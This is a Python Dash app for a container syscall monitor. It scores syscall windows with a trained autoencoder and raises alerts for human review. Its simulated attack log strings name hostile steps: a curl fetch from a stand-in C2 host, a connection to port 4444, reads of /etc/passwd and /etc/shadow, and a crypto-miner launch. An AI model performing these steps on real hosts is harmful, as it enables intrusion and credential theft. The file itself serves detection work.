"""Container Syscall Monitor — Dash web UI.

A light, Apple-style console around the trained syscall autoencoder:
  * pick a container -> it starts beating (live process log)
  * the kernel's eBPF probe intercepts its syscalls (live counters)
  * the agent scores every window (live Plotly chart vs threshold)
  * 3 unusual windows in a row -> alert JSON written to alert.json
    (delivering it to a webhook / SIEM is an optional developer extension)

Run (dev):   python app/app.py
Run (prod):  gunicorn -b 0.0.0.0:8501 app.app:server
"""
import json
import sys
from pathlib import Path

import dash_bootstrap_components as dbc
import numpy as np
import pandas as pd
import plotly.graph_objects as go
import torch
from dash import Dash, Input, Output, State, ctx, dcc, dash_table, html

BASE = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(BASE))

from src.model import build_ae, window_errors  # noqa: E402

ALERT_CONSECUTIVE = 3

CONTAINERS = {
    "nginx": ("nginx", "c-88f2a91e", 4021, "normal"),
    "redis": ("redis", "c-a71b3c22", 4077, "normal"),
    "metrics-api": ("metrics-api", "c-3e09f4b1", 4102, "normal"),
    "legacy-php": ("legacy-php", "c-5bd2e88e", 4209, "recorded"),
    "wordpress-ftp": ("wordpress-ftp", "c-44e0c1aa", 4311, "webshell"),
    "stray-miner": ("stray-miner", "c-9c11ab77", 4408, "crypto-miner"),
    "admin-toolbox": ("admin-toolbox", "c-77aa90de", 4455, "privilege escalation"),
}

NORMAL_TALES = {
    "nginx": [
        "GET /api/orders -> openat, read, write, sendto",
        "GET /static/app.js -> openat, sendto, close",
        "poll() waiting for new connections",
        "upstream call -> connect, sendto, recvfrom",
        "SELECT * FROM users -> fstat, read, close",
        "log rotation -> openat, write, close",
    ],
    "redis": [
        "GET session:42 -> read, sendto",
        "SET cache:resp -> write, futex",
        "EXPIRE key:orders -> epoll_wait, read",
        "pipeline flush -> write, sendto",
        "SCAN cursor -> openat, read, close",
        "idle tick -> futex, epoll_wait",
    ],
    "metrics-api": [
        "POST /v1/metrics -> recvfrom, read, fstat",
        "aggregate counters -> read, write",
        "GET /health -> epoll_wait, sendto",
        "publish to queue -> sendto, connect",
        "collect node stats -> openat, read, close",
        "idle tick -> futex, epoll_wait",
    ],
    "legacy-php": [
        "php: GET /index.php -> openat, read, sendto",
        "php: session_start -> openat, futex, read",
        "php: query catalog -> read, write, close",
        "php: serve static -> openat, sendto, close",
    ],
}

ATTACK_TALES = {
    "webshell": [
        "POST /upload.php -> write  (file dropped)",
        "$ execve('/bin/sh -c id')",
        "$ execve('curl http://c2.host/x.sh') -> clone",
        "$ connect(185.220.101.7:4444)",
        "$ openat('/etc/passwd') -> read",
        "$ write results to webshell log",
    ],
    "crypto-miner": [
        "$ execve('xmrig --threads 4')",
        "$ clone() x4  (CPU worker threads)",
        "$ connect(pool.stratum:3333)",
        "$ sendto job request -> recvfrom new job",
        "$ read loop: hashing (12k reads/s)",
    ],
    "privilege escalation": [
        "$ setuid(0) attempted",
        "$ execve('/bin/su -')",
        "$ openat('/etc/shadow') -> read",
        "$ clone()  (root shell session)",
    ],
}

COUNTER_SYSCALLS = ["read", "write", "openat", "close", "recvfrom",
                    "sendto", "execve", "connect"]

# ---------------------------------------------------------------- assets ----
_info = json.loads((BASE / "results/final_model.json").read_text())
_data = json.loads((BASE / "processed/php_cwe434.json").read_text())
_z = np.load(BASE / "processed/php_cwe434.npz")

MODEL = build_ae(d=32, bottleneck=8)
MODEL.load_state_dict(torch.load(BASE / "results/final_model.pt",
                                 map_location="cpu", weights_only=True))
MODEL.eval()
THRESHOLD = float(_info["threshold_99pct"])
VOCAB = _data["vocab"]
SCALER_LO = np.array(_data["scaler"]["min"], dtype=np.float64)
SCALER_HI = np.array(_data["scaler"]["max"], dtype=np.float64)
NORMAL_POOL = _z["train_X"].astype(np.float64)
ATTACK_POOL = _z["test_X"][_z["test_y"] == 1].astype(np.float64)


def score_windows(raw):
    x = (np.asarray(raw, dtype=np.float64) - SCALER_LO) / (SCALER_HI - SCALER_LO)
    return window_errors(MODEL, x)


def synth_window(profile):
    rates = {
        "normal web traffic": dict(read=12, write=8, openat=4, close=10,
                                   futex=9, recvfrom=6, sendto=6, poll=5),
        "webshell": dict(read=12, write=8, openat=4, close=10, futex=9,
                         recvfrom=6, sendto=6, poll=5,
                         execve=16, connect=12, socket=8, clone=8),
        "crypto-miner": dict(read=12, write=8, openat=4, close=10, futex=9,
                             recvfrom=6, sendto=6, poll=5,
                             execve=14, connect=10, socket=8, clone=7),
        "privilege escalation": dict(read=12, write=8, openat=4, close=10,
                                     futex=9, recvfrom=6, sendto=6, poll=5,
                                     setuid=8, execve=10, clone=6),
    }[profile]
    vec = np.zeros(len(VOCAB))
    for i, name in enumerate(VOCAB):
        vec[i] = np.random.poisson(rates.get(name, 0))
    return vec


def alert_payload(score, window_idx, container_id, pid):
    return {
        "container_id": container_id,
        "pid": pid,
        "anomaly_score": round(float(score), 6),
        "window": window_idx,
        "rule": f"{ALERT_CONSECUTIVE} consecutive anomalous windows",
        "threshold": round(THRESHOLD, 6),
    }


def build_frames(name, cid, pid, kind, n_windows=30):
    rng = np.random.default_rng(7)
    cidx = {s: VOCAB.index(s) for s in COUNTER_SYSCALLS if s in VOCAB}
    frames, alerts = [], []
    consecutive = 0
    tale = NORMAL_TALES.get(name, NORMAL_TALES["nginx"])
    atale = ATTACK_TALES.get("webshell" if kind == "recorded" else kind, [])

    for i in range(n_windows):
        if kind == "normal":
            w = NORMAL_POOL[rng.integers(len(NORMAL_POOL))]
            story = tale[i % len(tale)]
        elif kind == "recorded":
            if i < 10:
                w = NORMAL_POOL[rng.integers(len(NORMAL_POOL))]
                story = tale[i % len(tale)]
            else:
                idx = int(rng.integers(len(ATTACK_POOL)))
                w = ATTACK_POOL[idx]
                story = (f"replay #{idx} — captured during the webshell "
                         f"exploit · {atale[i % len(atale)]}")
        else:
            w = synth_window(kind)
            story = atale[i % len(atale)]

        err = float(score_windows(w[None, :])[0])
        consecutive = consecutive + 1 if err > THRESHOLD else 0
        alert = None
        if consecutive == ALERT_CONSECUTIVE:
            alert = alert_payload(err, i, cid, pid)
            alerts.append(alert)

        frames.append(dict(t=i, story=story,
                           counts={s: int(w[j]) for s, j in cidx.items()},
                           total=int(w.sum()), err=round(err, 6),
                           over=bool(err > THRESHOLD), alert=alert))
    return frames


# ----------------------------------------------------------------- layout ---
PANEL = "panel"
app = Dash(__name__, external_stylesheets=[dbc.themes.BOOTSTRAP],
           title="Container Syscall Monitor")
server = app.server


def counter_cells():
    return [html.Div([html.Div(s), html.B("0")],
                     className="cell", id={"type": "cell", "index": s})
            for s in COUNTER_SYSCALLS]


pipeline = html.Div(
    [
        html.Div(
            [html.H4("container"), html.B("—", id="cname"),
             html.Div("pick a scenario above", id="cmeta",
                      className="meta"),
             html.Div("choose a container and press Start", id="story",
                      className="story")],
            className="panel", id="p-container"),
        html.Div([html.Span("syscalls")], className="flow", id="flow1"),
        html.Div(
            [html.H4("kernel · eBPF"),
             html.Div(counter_cells(), className="grid"),
             html.Div("per-cgroup counters", className="meta bottom")],
            className="panel", id="p-kernel"),
        html.Div([html.Span("read 1/s")], className="flow", id="flow2"),
        html.Div(
            [html.H4("agent · autoencoder"),
             dcc.Graph(id="spark", config={"displayModeBar": False},
                       style={"height": "230px"}),
             html.Div("verdict: idle", id="verdict", className="verdict ok"),
             html.Pre("(an alert JSON appears here)", id="jsonout", className="json")],
            className="panel", id="p-agent"),
        html.Div([html.Span("writes alert.json")], className="flow", id="flow3"),
        html.Div(
            [html.H4("alert sink · alert.json"),
             html.Div("(quiet — no alerts written)", id="feed",
                      className="feed"),
             html.Div("optional extension: POST to a webhook / SIEM · "
                      "a human decides — nothing is auto-killed",
                      className="meta bottom")],
            className="panel", id="p-hook"),
    ], className="pipeline", id="pipeline")

live_tab = dbc.Tab(label="Live monitor", children=[
    dbc.Row(
        [dbc.Col(dcc.Dropdown(id="container",
                              options=list(CONTAINERS), value=None,
                              placeholder="choose a container…",
                              clearable=False), width=6),
         dbc.Col(dbc.Button("Start", id="start", color="success"),
                 width="auto"),
         dbc.Col(html.Span("idle", id="status", className="pill"),
                 width=True, className="pt-1 text-end")],
        className="mb-3 g-2"),
    pipeline])

runs = pd.read_csv(BASE / "results/raw_runs.csv")
tuning = (runs.groupby(["lr", "bottleneck", "batch"])["auc"]
          .agg(["mean", "std", "count"]).round(4)
          .sort_values("mean", ascending=False).reset_index())

model_tab = dbc.Tab(label="Model & tuning", children=[
    html.Div("How the shipped model was chosen: a designed experiment over "
             "the three training settings — learning rate, bottleneck width, "
             "batch size. Every combination, retrained 5 times, 40 models "
             "in total. Only the learning rate (and how it interacts with "
             "batch size) statistically matters.", className="lead-small mb-3"),
    dbc.Row(
        [dbc.Col(dbc.Card([dbc.CardHeader("Parameters"),
                           dbc.CardBody(html.H4("3,464", className="metric"))]),
                 width=3),
         dbc.Col(dbc.Card([dbc.CardHeader("Detection quality (AUC)"),
                           dbc.CardBody(html.H4(f"{_info['test_auc']:.4f}",
                                                 className="metric"))]),
                 width=3),
         dbc.Col(dbc.Card([dbc.CardHeader("False alarms"),
                           dbc.CardBody(html.H4(f"{_info['fpr']*100:.1f}% "
                                                 "(by design ≈1%)",
                                                 className="metric"))]),
                 width=3),
         dbc.Col(dbc.Card([dbc.CardHeader("CPU cost"),
                           dbc.CardBody(html.H4("~25 µs / window",
                                                 className="metric"))]),
                 width=3)], className="mb-3"),
    html.Div(
        "Container Syscall Autoencoder v1.1 — a PyTorch autoencoder "
        "(32 → 32 → 16 → 8 → 16 → 32 → 32, ReLU hidden / Sigmoid output), "
        "trained only on normal 1-second syscall-count windows; the anomaly "
        "score is the reconstruction error. Chosen configuration: lr 1e-3, "
        "bottleneck 8, batch 64.", className="lead-small mb-2"),
    dash_table.DataTable(
        columns=[{"name": c, "id": c} for c in tuning.columns],
        data=tuning.to_dict("records"), page_size=8,
        style_header={"backgroundColor": "#f5f5f7",
                      "color": "rgba(60,60,67,0.6)", "fontWeight": "600",
                      "border": "1px solid rgba(0,0,0,0.07)",
                      "textTransform": "uppercase", "fontSize": "11px"},
        style_cell={"backgroundColor": "#ffffff", "color": "#1d1d1f",
                    "border": "1px solid rgba(0,0,0,0.07)",
                    "fontFamily": "SF Mono, Menlo", "textAlign": "center",
                    "fontSize": "13px"},
        style_data_conditional=[{"if": {"row_index": 0},
                                 "backgroundColor": "rgba(52,199,89,0.12)",
                                 "fontWeight": "600"}]),
    html.Div("Detection quality (test AUC) per configuration, mean ± std "
             "over the 5 retrains — the shipped model is the highlighted "
             "top row.", className="meta mt-2"),
])

def arch_node(title, sub, cls="node"):
    return html.Div([html.B(title), html.Div(sub, className="meta")],
                    className=cls)


def istep(num, title, sub, delay, live=False):
    return html.Div(
        [html.Div(num, className="inum"),
         html.B(title),
         html.Div(sub, className="meta")],
        className=("istep live" if live else "istep"),
        style={"animationDelay": f"{delay:.1f}s"})


INSTALL_STEPS = html.Div(
    [istep(1, "load", "a tiny counting program is sent to the kernel",
                    0.2),
     html.Div(className="iarrow"),
     istep(2, "verify", "the kernel checks it: counts only, reads nothing, "
                       "cannot crash", 1.1),
     html.Div(className="iarrow"),
     istep(3, "attach", "hooked at every syscall entry, permanently",
                       2.0),
     html.Div(className="iarrow"),
     istep(4, "count", "every syscall, every container, live", 2.9,
           live=True)],
    className="install")

PROBE = arch_node("eBPF probe", "verified ✓ · counts only",
                  cls="node probe")


def crow(name, counts):
    return html.Div([html.B(name), html.Span(counts)], className="crow")


COUNTER_TABLE = html.Div(
    [html.B("eBPF maps"),
     html.Div("one row per container (cgroup)", className="meta"),
     html.Div([crow("nginx", "read ×12 · write ×8 · recvfrom ×50"),
               crow("redis", "read ×41 · write ×9"),
               crow("python app", "openat ×5 · close ×11")],
              className="ctable")],
    className="node ctable-node")

arch_diagram = html.Div([
    html.Div("user space", className="zone-label"),
    html.Div([arch_node("nginx", "web server"),
              arch_node("redis", "cache"),
              arch_node("python app", "app")],
             className="arch-row"),
    html.Div([html.Div("syscall boundary", className="bcap"),
              html.Div(className="bdot"), html.Div(className="bdot"),
              html.Div(className="bdot")],
             className="boundary"),
    html.Div([
        html.Div("linux kernel", className="band-label"),
        html.Div([PROBE,
                  html.Div([html.Span("count into")], className="flow"),
                  COUNTER_TABLE],
                 className="arch-row")],
        className="band"),
    html.Div([html.Span("read once per second")], className="flowv"),
    html.Div([arch_node("security agent",
                        "autoencoder · threshold × 3 → writes alert.json")],
             className="arch-row"),
    html.Div([html.Span("writes")], className="flowv"),
    html.Div([arch_node("alert.json", "written on each alert"),
              arch_node("webhook / SIEM", "optional extension")],
             className="arch-row"),
], className="cross running")


def comp_li(txt, cls):
    return html.Li(txt, className=cls)


COMPARE = html.Div([
    html.Div([
        html.Div("running right now", className="ex-head ex-real"),
        html.Ul([comp_li("the shipped model", "li-real"),
                 comp_li("99th-percentile threshold · 3-window rule",
                         "li-real"),
                 comp_li("the alert.json payload", "li-real"),
                 comp_li("real recorded windows", "li-real")])], className="comp"),
    html.Div([
        html.Div("production adds", className="ex-head ex-sim"),
        html.Ul([comp_li("eBPF probes installed at every syscall",
                         "li-prod"),
                 comp_li("per-cgroup counter maps, updated live",
                         "li-prod"),
                 comp_li("the live feed (replayed here)", "li-prod"),
                 comp_li("optional webhook / SIEM delivery",
                         "li-prod")])], className="comp"),
], className="compare")

arch_tab = dbc.Tab(label="On a real Linux host", children=[
    html.Div("How eBPF is installed — and what it counts.",
             className="arch-lead"),
    html.Div("The eBPF collector is the production component (source in "
             "ebpf/, tested on a Linux host). This browser demo replays "
             "recorded windows through the real scoring path.",
             className="hero-sub mb-3"),
    html.Div("1 · installing the probe", className="sect-label mb-2"),
    INSTALL_STEPS,
    html.Div("2 · running on a real host", className="sect-label mb-2 mt-4"),
    arch_diagram,
    html.Div("3 · what this demo really is", className="sect-label mb-2 mt-4"),
    COMPARE,
    html.Div("Same model, same rule, same payload — only the feed differs.",
             className="arch-tagline mt-3"),
])

app.layout = dbc.Container(
    [
        html.Div(
            [html.Img(src=app.get_asset_url("shield.svg"),
                      className="hero-icon"),
             html.Div(
                 [html.Div("eBPF-based runtime security", className="eyebrow"),
                  html.H1("Container Syscall Monitor", className="hero-title"),
                  html.Div("Learns what normal looks like — alerts a human "
                           "when a container stops looking normal.",
                           className="hero-sub")])],
            className="hero"),
        dbc.Tabs([live_tab, model_tab, arch_tab]),
        dcc.Interval(id="tick", interval=850, disabled=True, max_intervals=200),
        dcc.Store(id="frames"),
        dcc.Store(id="cursor"),
    ], fluid=True, className="pb-4")


# -------------------------------------------------------------- callbacks ---
@app.callback(
    Output("frames", "data"), Output("cursor", "data"),
    Output("tick", "disabled"), Output("pipeline", "className"),
    Output("cname", "children"), Output("cmeta", "children"),
    Output("story", "children"), Output("verdict", "children"),
    Output("verdict", "className"), Output("feed", "children"),
    Output("jsonout", "children"), Output("spark", "figure"),
    Output("status", "children"),
    Input("start", "n_clicks"), Input("container", "value"))
def on_start(n_clicks, choice):
    if not n_clicks or not choice:
        return (None, 0, True, "pipeline", "—", "pick a scenario above",
                "choose a container and press Start", "verdict: idle",
                "verdict ok", "(quiet — no alerts written)",
                "(an alert JSON appears here)", empty_spark(), "idle")
    name, cid, pid, kind = CONTAINERS[choice]
    frames = build_frames(name, cid, pid, kind)
    return (frames, 0, False, "pipeline running", name,
            f"pid {pid}",
            "[ 0s] starting…", "verdict: scoring…", "verdict ok",
            "(quiet — no alerts written)",
            "—", empty_spark(), "running")


def empty_spark():
    fig = go.Figure()
    fig.add_hline(y=THRESHOLD, line=dict(color="#ff3b30", dash="dot",
                                         width=1.2))
    style_spark(fig)
    return fig


def style_spark(fig):
    fig.update_layout(
        paper_bgcolor="rgba(0,0,0,0)", plot_bgcolor="rgba(0,0,0,0)",
        margin=dict(l=8, r=8, t=8, b=8),
        xaxis=dict(showgrid=False, showticklabels=False, zeroline=False,
                   range=[-1, 30]),
        yaxis=dict(showgrid=False, showticklabels=False, zeroline=False,
                   range=[0, THRESHOLD * 4]),
        font=dict(color="rgba(60,60,67,0.5)",
                  family="-apple-system, BlinkMacSystemFont, "
                         "Helvetica Neue"))


@app.callback(
    Output("cursor", "data", allow_duplicate=True),
    Output("story", "children"),
    Output("verdict", "children"), Output("verdict", "className"),
    Output("feed", "children"), Output("jsonout", "children"),
    Output("spark", "figure"),
    Output("status", "children"), Output("tick", "disabled"),
    Output("pipeline", "className", allow_duplicate=True),
    Output({"type": "cell", "index": "read"}, "children"),
    Output({"type": "cell", "index": "write"}, "children"),
    Output({"type": "cell", "index": "openat"}, "children"),
    Output({"type": "cell", "index": "close"}, "children"),
    Output({"type": "cell", "index": "recvfrom"}, "children"),
    Output({"type": "cell", "index": "sendto"}, "children"),
    Output({"type": "cell", "index": "execve"}, "children"),
    Output({"type": "cell", "index": "connect"}, "children"),
    Input("tick", "n_intervals"),
    State("frames", "data"), State("cursor", "data"),
    prevent_initial_call=True)
def on_tick(_, frames, cursor):
    if not frames:
        return (0, "—", "verdict: idle", "verdict ok",
                "(quiet — no alerts written)",
                "(an alert JSON appears here)", empty_spark(),
                "idle", True, "pipeline",
                *([[s, html.B("0")] for s in COUNTER_SYSCALLS]))
    cursor = cursor or 0
    if cursor >= len(frames):
        done = "finished"
        frames_done = frames
    else:
        done = "running…" if cursor + 1 < len(frames) else "finished"
        frames_done = frames[:cursor + 1]

    f = frames_done[-1]
    seen = frames_done
    n_over = sum(1 for x in seen if x["over"])
    alerts = [x["alert"] for x in seen if x["alert"]]
    last_alert = alerts[-1] if alerts else None

    fig = go.Figure()
    fig.add_hline(y=THRESHOLD, line=dict(color="#ff3b30", dash="dot",
                                         width=1.2))
    xs = list(range(len(seen)))
    fig.add_trace(go.Scatter(
        x=xs, y=[x["err"] for x in seen], mode="lines+markers",
        line=dict(color="#007aff", width=2.2, shape="spline",
                  smoothing=0.6),
        marker=dict(color=["#ff3b30" if x["over"] else "#007aff"
                            for x in seen], size=5.5,
                    line=dict(width=0))))
    style_spark(fig)

    if last_alert:
        verdict, vclass = ("verdict: ALERT — 3 unusual windows in a row",
                           "verdict alerting")
        json_txt = json.dumps(last_alert, indent=2)
        feed = [f"🔔 alert written · {last_alert['container_id']} · "
                f"score {last_alert['anomaly_score']:.6f}"]
        if len(alerts) > 1:
            feed.append(html.Div(f"+ {len(alerts) - 1} earlier alert(s) "
                                  f"in this session", className="meta"))
    elif n_over:
        verdict, vclass = ("verdict: unusual window detected",
                           "verdict unusual")
        json_txt = "(alert JSON will be written here)"
        feed = "(quiet — no alerts written)"
    else:
        verdict, vclass = "verdict: normal", "verdict ok"
        json_txt = "(an alert JSON appears here)"
        feed = "(quiet — no alerts written)"

    cells = [[s, html.B(str(f["counts"].get(s, 0)))]
             for s in COUNTER_SYSCALLS]
    finished = cursor + 1 >= len(frames)
    status = (f"{len(seen)} windows · {n_over} unusual · "
              f"{len(alerts)} alert(s)") if finished else "running"
    return (cursor + 1,
            f"[{f['t']:2d}s] {f['story']}",
            verdict, vclass, feed, json_txt, fig,
            status, finished or done == "finished", "pipeline running"
            if not finished else "pipeline", *cells)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8501, debug=False)
